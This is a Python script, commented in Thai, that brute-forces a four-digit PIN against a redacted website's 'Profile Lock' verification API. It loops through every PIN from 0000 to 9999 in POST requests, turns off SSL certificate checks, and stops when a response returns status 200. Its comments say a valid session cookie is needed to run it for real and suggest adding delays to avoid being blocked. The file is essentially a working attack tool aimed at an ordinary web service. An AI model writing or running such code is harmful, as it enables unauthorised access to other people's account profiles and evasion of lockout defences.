import requests
import json
import time
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# ปิดการแจ้งเตือน InsecureRequestWarning สำหรับการใช้ verify=False
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

## ----------------------------------------------------------------------
## 1. กำหนด URL สำหรับ API
## ----------------------------------------------------------------------
# เป้าหมาย: XXXXXXX Profile Lock API
URL = "https://www.XXXXXXX.com/"

## ----------------------------------------------------------------------
## 2. กำหนด Headers
## ----------------------------------------------------------------------
# **สำคัญมาก:** ในการยิง API จริงของ XXXXXXX คุณต้องใส่ 'Cookie' ที่ถูกต้องด้วย
HEADERS = {
    "Accept": "application/json, text/javascript, */*",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "th-TH,th;q=0.9",
    "Content-Type": "application/json", 
    "Origin": "https://www.XXXXXXX.com", 
    "Referer": "https://www.XXXXXXX.com/browse", 
    "User-Agent": "XXXXXXX",
    # หากคุณต้องการให้ Request นี้สำเร็จ คุณต้องเพิ่ม Cookie ที่ถูกต้อง
}

## ----------------------------------------------------------------------
## 3. กำหนด Payload (Data ที่จะส่ง) - 'pin' จะถูกเปลี่ยนในลูป
## ----------------------------------------------------------------------
BASE_PAYLOAD = {
    "action": "verify",
    "authURL": "",
    "guid": "",
    "pin": "0000" # ค่านี้จะถูกแทนที่ด้วยค่าในลูป
}

print(f"🚩 เริ่มต้นการทดสอบ Brute-Force PIN ไปยัง: {URL}")
print(f"จะทำการทดสอบ PIN ตั้งแต่ 0000 ถึง 9999 และหยุดเมื่อพบ Status Code 200")
print("-" * 50)

# วนลูปตั้งแต่ 0 ถึง 9999 (รวม 10,000 ครั้ง)
for pin_attempt in range(10000):
    # จัดรูปแบบตัวเลขให้เป็นสตริง 4 หลัก โดยเติม 0 ข้างหน้า เช่น 1 -> "0001"
    current_pin = f"{pin_attempt:04d}"
    
    # อัพเดตค่า 'pin' ใน Payload
    BASE_PAYLOAD["pin"] = current_pin
    
    try:
        # ยิง POST Request
        # ใช้ verify=False เพื่อข้ามการตรวจสอบ SSL Cert 
        response = requests.post(
            URL, 
            headers=HEADERS, 
            json=BASE_PAYLOAD, 
            verify=False 
        )

        # แสดงผลลัพธ์ของ PIN ปัจจุบันและ Status Code
        print(f"PIN: {current_pin} | Status Code: {response.status_code}")
        
        # ตรวจสอบเงื่อนไขการหยุด: Status Code 200
        if response.status_code == 200:
            print("\n" + "=" * 50)
            print(f"🎉 สำเร็จ! พบ Status Code 200 ที่ PIN: {current_pin}")
            print("Response ที่ได้รับ:")
            try:
                # พิมพ์ JSON Response
                print(json.dumps(response.json(), indent=4))
            except requests.exceptions.JSONDecodeError:
                # พิมพ์ Text Response
                print(response.text)
            print("=" * 50)
            break  # หยุดลูปทันที
            
        # อาจเพิ่มความหน่วง (delay) ระหว่างการยิงแต่ละครั้งเพื่อหลีกเลี่ยงการถูกบล็อก
        # time.sleep(0.5) 
        
    except requests.exceptions.ConnectionError:
        print(f"❌ PIN: {current_pin} | ข้อผิดพลาดในการเชื่อมต่อ (Connection Error)")
        time.sleep(5) # รอสักครู่ก่อนลองใหม่
    except Exception as e:
        print(f"❌ PIN: {current_pin} | เกิดข้อผิดพลาดที่ไม่คาดคิด: {e}")
        time.sleep(1)

# หากลูปจบโดยไม่มี Status Code 200
else:
    print("\n" + "-" * 50)
    print("⚠️ การทดสอบเสร็จสิ้น: ไม่พบ Status Code 200 ในช่วง PIN 0000 ถึง 9999")
    print("-" * 50)